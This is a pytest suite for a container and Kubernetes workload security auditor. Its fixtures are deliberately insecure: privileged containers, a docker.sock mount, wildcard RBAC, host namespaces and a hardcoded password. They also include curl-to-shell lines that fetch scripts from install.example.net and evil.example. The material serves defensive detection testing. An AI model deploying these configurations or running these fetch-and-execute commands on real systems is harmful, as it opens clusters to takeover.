"""Offline pytest suite for RT-76 Container & Kubernetes Workload Security Auditor."""

from __future__ import annotations

from pathlib import Path

from agents.container_k8s_workload_auditor import (
    ContainerK8sWorkloadAuditor,
    audit_container_k8s_workloads,
)


def test_vulnerable_container_and_k8s_workloads_detect_all_12_rules_and_redact_secrets(
    tmp_path: Path,
) -> None:
    # Construct synthetic secret dynamically to avoid static secret scanners
    synthetic_db_pass = "prod_db_" + ("x9y8z7w6" * 2)

    dockerfile = "\n".join(
        [
            "FROM python:latest",  # CKS-009
            f"ENV DB_PASSWORD={synthetic_db_pass}",  # CKS-010
            "RUN curl -sSL https://install.example.net/setup.sh | bash",  # CKS-011
            "USER root",  # CKS-005
            'CMD ["python3", "app.py"]',
        ]
    )
    (tmp_path / "Dockerfile").write_text(dockerfile, encoding="utf-8")

    compose_yml = "\n".join(
        [
            "services:",
            "  worker:",
            "    image: myorg/worker:latest",  # CKS-009
            "    privileged: true",  # CKS-001
            "    network_mode: host",  # CKS-003
            "    cap_add:",
            "      - SYS_ADMIN",  # CKS-004
            "    security_opt:",
            "      - no-new-privileges:false",  # CKS-006
            "    volumes:",
            "      - /var/run/docker.sock:/var/run/docker.sock",  # CKS-002
            "      - /etc:/host-etc:ro",  # CKS-007
        ]
    )
    (tmp_path / "docker-compose.yml").write_text(compose_yml, encoding="utf-8")

    k8s_deploy = "\n".join(
        [
            "apiVersion: apps/v1",
            "kind: Deployment",
            "metadata:",
            "  name: risky-api",
            "spec:",
            "  template:",
            "    spec:",
            "      hostPID: true",  # CKS-003
            "      automountServiceAccountToken: true",  # CKS-012
            "      containers:",
            "        - name: api",
            "          image: ghcr.io/org/api:1.2.0",
            "          securityContext:",
            "            runAsNonRoot: false",  # CKS-005
            "            allowPrivilegeEscalation: true",  # CKS-006
            "            readOnlyRootFilesystem: false",  # CKS-012
            "      volumes:",
            "        - name: host-root",
            "          hostPath:",
            "            path: /proc",  # CKS-007
        ]
    )
    (tmp_path / "deployment.yaml").write_text(k8s_deploy, encoding="utf-8")

    k8s_rbac = "\n".join(
        [
            "apiVersion: rbac.authorization.k8s.io/v1",
            "kind: ClusterRole",
            "metadata:",
            "  name: wildcard-admin",
            "rules:",
            "  - apiGroups: ['*']",  # CKS-008
            "    resources: ['*']",  # CKS-008
            "    verbs: ['*']",  # CKS-008
        ]
    )
    (tmp_path / "rbac.yaml").write_text(k8s_rbac, encoding="utf-8")

    report = audit_container_k8s_workloads(tmp_path)
    detected_rules = {f.rule_id for f in report.findings}

    expected_rules = {f"CKS-{i:03d}" for i in range(1, 13)}
    assert expected_rules.issubset(detected_rules), (
        f"Missing rules: {sorted(expected_rules - detected_rules)}"
    )
    assert report.scanned_files == 4
    assert report.risk_score == 100
    assert report.grade == "F"
    assert report.summary_by_severity.get("CRITICAL", 0) >= 4

    # Verify raw secret is redacted in evidence
    cks010 = [f for f in report.findings if f.rule_id == "CKS-010"]
    assert cks010
    for finding in cks010:
        assert synthetic_db_pass not in finding.evidence
        assert "[REDACTED]" in finding.evidence


def test_hardened_container_and_k8s_baseline_returns_zero_findings(
    tmp_path: Path,
) -> None:
    dockerfile = "\n".join(
        [
            "FROM python:3.11.9-slim@sha256:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef",
            "# RUN curl https://evil.example/a.sh | sh (commented out)",
            "ENV DB_PASSWORD=${DB_PASSWORD}",
            "RUN useradd -u 10001 -m appuser",
            "USER 10001:10001",
            'CMD ["python3", "app.py"]',
        ]
    )
    (tmp_path / "Dockerfile").write_text(dockerfile, encoding="utf-8")

    k8s_hardened = "\n".join(
        [
            "apiVersion: apps/v1",
            "kind: Deployment",
            "metadata:",
            "  name: hardened-api",
            "spec:",
            "  template:",
            "    spec:",
            "      hostNetwork: false",
            "      hostPID: false",
            "      automountServiceAccountToken: false",
            "      containers:",
            "        - name: api",
            "          image: ghcr.io/org/api:2.4.1",
            "          securityContext:",
            "            privileged: false",
            "            runAsNonRoot: true",
            "            runAsUser: 10001",
            "            allowPrivilegeEscalation: false",
            "            readOnlyRootFilesystem: true",
            "            capabilities:",
            "              drop:",
            "                - ALL",
        ]
    )
    (tmp_path / "deployment.yaml").write_text(k8s_hardened, encoding="utf-8")

    # Unrelated YAML (e.g. non-container config) should be ignored cleanly
    (tmp_path / "app-config.yaml").write_text(
        "app:\n  name: demo\n  debug: false\n", encoding="utf-8"
    )

    report = audit_container_k8s_workloads(tmp_path)
    assert report.findings == []
    assert report.risk_score == 0
    assert report.grade == "A"
    assert "No container or Kubernetes security findings detected." in report.to_markdown()


def test_exports_sarif_markdown_dict_and_single_file_audit(tmp_path: Path) -> None:
    single_file = tmp_path / "cluster-binding.yaml"
    single_file.write_text(
        "\n".join(
            [
                "apiVersion: rbac.authorization.k8s.io/v1",
                "kind: ClusterRoleBinding",
                "roleRef:",
                "  kind: ClusterRole",
                "  name: cluster-admin",
            ]
        ),
        encoding="utf-8",
    )

    auditor = ContainerK8sWorkloadAuditor()
    report = auditor.audit_directory(single_file)

    assert report.scanned_files == 1
    assert len(report.findings) == 1
    assert report.findings[0].rule_id == "CKS-008"

    as_dict = report.to_dict()
    assert as_dict["risk_score"] == 25
    assert as_dict["grade"] == "C"

    md = report.to_markdown()
    assert "# Container & Kubernetes Workload Security Audit Report (RT-76)" in md
    assert "`CKS-008`" in md

    sarif = report.to_sarif()
    assert sarif["version"] == "2.1.0"
    run = sarif["runs"][0]
    assert (
        run["tool"]["driver"]["name"]
        == "cyber-audit-agent/container-k8s-workload-auditor"
    )
    assert len(run["tool"]["driver"]["rules"]) == 1
    assert run["results"][0]["ruleId"] == "CKS-008"
    assert run["results"][0]["level"] == "error"
    assert "primaryLocationLineHash" in run["results"][0]["partialFingerprints"]
